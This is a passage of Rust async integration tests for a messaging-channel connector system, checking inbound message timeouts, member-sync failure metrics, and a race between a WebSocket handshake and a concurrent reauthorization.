        Vec::new(),
        false,
    );
    inner_bot.upsert_space(
        space_meta(oc_bot_mem, V2SpaceKind::Group, "Bot成员复用群"),
        Vec::new(),
        true,
    );
    faulty_bot.set_fault(oc_bot_to, GetSpaceFault::Delay(Duration::from_secs(5)));

    let bot_ok_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_bot,
        env_msg("ev_bot_ok", oc_bot_ok, "bot ok", 51),
        Duration::from_secs(1),
    )
    .await
    .expect("bot ok inbound");
    assert!(matches!(
        bot_ok_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty_bot.get_space_calls(oc_bot_ok), 1);

    let t_bot_to = std::time::Instant::now();
    let bot_to_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_bot,
        env_msg("ev_bot_to", oc_bot_to, "bot timeout", 52),
        Duration::from_millis(80),
    )
    .await
    .expect("bot timeout inbound");
    assert!(matches!(
        bot_to_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert!(
        t_bot_to.elapsed() < Duration::from_millis(400),
        "bot describe_inbound re-waited on slow get_space: {:?}",
        t_bot_to.elapsed()
    );
    assert_eq!(faulty_bot.get_space_calls(oc_bot_to), 1);

    let mut bot_mem_caps = bound_bot.hello().capabilities;
    bot_mem_caps.audience = CapabilityState::available(AudienceSpec {
        can_list_spaces: false,
        can_list_members: true,
        reports_member_count: true,
        reports_external_boundary: false,
        receives_membership_events: false,
        cross_app_keys: Vec::new(),
    });
    bound_bot.update_capabilities(bot_mem_caps.clone());
    inner_bot.set_capabilities(bot_mem_caps);
    let bot_mem_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_bot,
        env_msg("ev_bot_mem", oc_bot_mem, "bot mem sync reuse", 53),
        Duration::from_secs(1),
    )
    .await
    .expect("bot member reuse inbound");
    assert!(matches!(
        bot_mem_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty_bot.get_space_calls(oc_bot_mem), 1);
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn_bot, oc_bot_ok, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "Bot单次预取成功群");
            assert_eq!(sp.kind, "channel");
            let sp_mem = spaces::find_as(r, WS, &conn_bot, oc_bot_mem, Some("feishu"))?.unwrap();
            assert_eq!(sp_mem.name, "Bot成员复用群");
            let meta = steve_store::channel_spaces::v2::get_meta(r, &sp_mem.id)?.unwrap();
            assert!(meta.members_complete);
            Ok(())
        })
        .unwrap();

    // 7. SF3 direct `sync_space_members_v2`: `list_members` failure records strictly one failure.
    let mut mem_fail_caps = bound.hello().capabilities;
    mem_fail_caps.audience = CapabilityState::available(AudienceSpec {
        can_list_spaces: false,
        can_list_members: true,
        reports_member_count: false,
        reports_external_boundary: false,
        receives_membership_events: false,
        cross_app_keys: Vec::new(),
    });
    bound.update_capabilities(mem_fail_caps.clone());
    inner.set_capabilities(mem_fail_caps);
    faulty.set_fail_list_members(true);

    let before_direct_total = metric_sum(counts, "steve_channel_v2_member_sync_failures_total");
    let before_direct_err = metric_count(
        counts,
        "steve_channel_v2_member_sync_failures_total",
        &[("source", "member_sync"), ("reason", "list_members_error")],
    );
    let synced = h
        .channels
        .sync_space_members_v2(WS, &conn, oc_healthy)
        .await
        .expect("direct sync_space_members_v2");
    assert!(!synced);
    assert_eq!(
        metric_sum(counts, "steve_channel_v2_member_sync_failures_total") - before_direct_total,
        1
    );
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_member_sync_failures_total",
            &[("source", "member_sync"), ("reason", "list_members_error")],
        ) - before_direct_err,
        1
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_hook_handshake_ready_does_not_overwrite_concurrent_reauth() {
    let _metric_guard = metric_test_lock().await;
    let counts = ensure_metric_recorder();
    let h = Harness::new();

    let inner = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    inner.set_plugin_id("calrace");
    inner.declare_extra_profile(ProfileDecl {
        id: "workspace_ops.v1".into(),
        spec_version: 1,
        capabilities: vec!["workspace.ops".into()],
    });
    inner.set_profile_handler(|req| match (req.profile.as_str(), req.method.as_str()) {
        ("workspace_ops.v1", "ops.manifest") => Ok(json!({
            "id": "calrace",
            "operations": [],
            "events": []
        })),
        _ => Err(ChannelError::invalid_field("method", "unknown")),
    });
    let driver = Arc::new(FaultySpaceDriver::new(inner));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, driver.clone())
        .await
        .expect("start ws server");

    // Seed connection row (`status = "ok"`) without flushing events to `ConnectionRuntime` yet.
    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ext_ws connection")
        .id;

    // Pause `ExtWsHook::once` inside `fetch_connector_manifest`, right before `report_while_live`
    // and `set_live`, while a concurrent task marks `reauth` before `stop` propagates.
    let entered = Arc::new(tokio::sync::Notify::new());
    let release = Arc::new(tokio::sync::Notify::new());
    driver.set_ops_manifest_barrier(entered.clone(), release.clone());

    h.flush_events().await;
    tokio::time::timeout(Duration::from_secs(5), entered.notified())
        .await
        .expect("ExtWsHook entered fetch_connector_manifest");

    h.conns
        .record(WS, &conn, Health::Auth("calendar auth revoked".into()))
        .await;
    let before_skipped = metric_count(
        counts,
        "steve_connections_stale_live_health_skipped_total",
        &[("status", "reauth")],
    );

    release.notify_one();

    let drivers = h.channels.drivers();
    eventually(
        "ExtWsHook skips stale Health::Ok on reauth without registering live session",
        || {
            let conn = conn.clone();
            async move {
                metric_count(
                    counts,
                    "steve_connections_stale_live_health_skipped_total",
                    &[("status", "reauth")],
                ) == before_skipped + 1
                    && drivers.get(&conn).is_none()
            }
        },
    )
    .await;

    // Give the hook task a brief tick to verify it returned cleanly instead of registering later.
    tokio::time::sleep(Duration::from_millis(50)).await;

    let (status, open_decision) = h
        .env
        .store()
        .read(|r| -> steve_channels::ChannelResult<(String, bool)> {
            let row = steve_store::Connections(r).get(&conn)?.expect("conn row");
            let dec = steve_store::DecisionRows(r)
                .open_for(WS, steve_modules::accounts::connections::SUBJECT, &conn)?
                .is_some();
            Ok((row.status, dec))
        })
        .unwrap();
    assert_eq!(status, "reauth");
    assert!(
        open_decision,
        "reauth decision must remain open after stale handshake Health::Ok"
    );
    assert!(drivers.get(&conn).is_none());
}
